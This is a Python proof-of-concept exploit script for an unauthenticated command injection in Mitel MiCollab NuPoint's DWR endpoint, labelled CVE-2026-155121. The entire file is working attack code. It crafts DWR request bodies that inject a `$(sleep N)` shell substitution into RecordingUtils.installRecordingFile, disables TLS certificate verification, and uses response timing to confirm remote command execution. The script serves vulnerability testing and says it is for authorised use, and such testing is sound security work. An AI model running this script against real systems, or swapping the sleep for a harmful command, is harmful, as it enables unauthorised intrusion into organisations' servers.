#!/usr/bin/env python3
"""CVE-2026-155121 - Mitel MiCollab NuPoint (NPM) DWR command injection (time-based PoC).

Sends an unauthenticated DWR call to RecordingUtils.installRecordingFile with a
`$(sleep N)` substitution in parameter 0, then measures the response time.

For authorised testing only.
"""
import argparse
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_PATH = "/npm-pwg/dwr/exec/RecordingUtils.installRecordingFile.dwr"
EXIT_VULN, EXIT_NOT_VULN, EXIT_UNDET = 0, 1, 2


def build_body(call_id, param0):
    """Build a DWR plain-text request body for RecordingUtils.installRecordingFile."""
    values = [param0, "poc-nonexistent-p1", "poc-nonexistent-p2", 0, "poc-nonexistent-p4"]
    lines = [
        "callCount=1",
        "c0-scriptName=RecordingUtils",
        "c0-methodName=installRecordingFile",
        "c0-id=%s" % call_id,
    ]
    for i, v in enumerate(values):
        if isinstance(v, int):
            lines.append("c0-param%d=Number:%d" % (i, v))
        else:
            lines.append("c0-param%d=String:%s" % (i, urllib.parse.quote(v, safe="")))
    lines.append("xml=true")
    return "\n".join(lines) + "\n"


def send(url, body, timeout, ctx):
    req = urllib.request.Request(
        url,
        data=body.encode("ascii"),
        method="POST",
        headers={"Content-Type": "text/plain", "User-Agent": "cve-2026-155121-poc"},
    )
    start = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            data = r.read()
            return r.status, data, time.monotonic() - start
    except urllib.error.HTTPError as e:
        data = e.read()
        return e.code, data, time.monotonic() - start
    except Exception as e:
        return None, str(e).encode("utf-8", "replace"), time.monotonic() - start


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-155121 Mitel MiCollab NuPoint DWR time-based command injection PoC")
    ap.add_argument("host", help="MiCollab base URL or hostname, e.g. https://micollab.example.com")
    ap.add_argument("--sleep", type=int, default=2, help="sleep seconds in the payload (default: 2)")
    ap.add_argument("--timeout", type=float, default=None,
                    help="HTTP timeout in seconds (default: sleep + 15)")
    ap.add_argument("--path", default=DEFAULT_PATH,
                    help="DWR exec path (default: %s)" % DEFAULT_PATH)
    ap.add_argument("--dry-run", action="store_true",
                    help="print the two request bodies and exit (no network traffic)")
    args = ap.parse_args()

    host = args.host if "://" in args.host else "https://" + args.host
    path = args.path if args.path.startswith("/") else "/" + args.path
    url = host.rstrip("/") + path
    timeout = args.timeout if args.timeout else args.sleep + 15

    control_body = build_body("poc_control", "poc-control-inert")
    probe_body = build_body("poc_probe", "poc-$(sleep %d)-probe" % args.sleep)

    if args.dry_run:
        print("POST %s" % url)
        print(control_body)
        print(probe_body)
        return 0

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # MiCollab uses a self-signed certificate by default

    status, body, t_control = send(url, control_body, timeout, ctx)
    text = body.decode("utf-8", "replace")
    if status is None:
        print("UNDETERMINED: control request failed: %s" % text)
        return EXIT_UNDET
    print("control: HTTP %d, %d bytes, %.2f s" % (status, len(body), t_control))
    if status == 401:
        print("NOT VULNERABLE: DWR exec rejected (HTTP 401, DwrAuthenticationFilter)")
        return EXIT_NOT_VULN
    if status != 200:
        print("NOT VULNERABLE: control request answered HTTP %d" % status)
        return EXIT_NOT_VULN
    if "DWREngine._handleResponse" not in text:
        print("UNDETERMINED: HTTP 200 but not a DWR response: %s" % text.strip()[:200])
        return EXIT_UNDET

    status2, body2, t_probe = send(url, probe_body, timeout, ctx)
    text2 = body2.decode("utf-8", "replace")
    if status2 is None:
        print("UNDETERMINED: probe request failed: %s" % text2)
        return EXIT_UNDET
    delta = t_probe - t_control
    print("probe:   HTTP %d, %d bytes, %.2f s (delta %.2f s)" % (status2, len(body2), t_probe, delta))

    threshold = max(0.5, args.sleep * 0.75)
    if delta >= threshold:
        print("VULNERABLE: probe delayed by %.2f s - sleep payload executed" % delta)
        return EXIT_VULN
    if status2 != 200:
        print("NOT VULNERABLE: probe request answered HTTP %d" % status2)
        return EXIT_NOT_VULN

    print("NOT VULNERABLE: no sleep delay (delta %.2f s < %.2f s)" % (delta, threshold))
    return EXIT_NOT_VULN


if __name__ == "__main__":
    sys.exit(main())
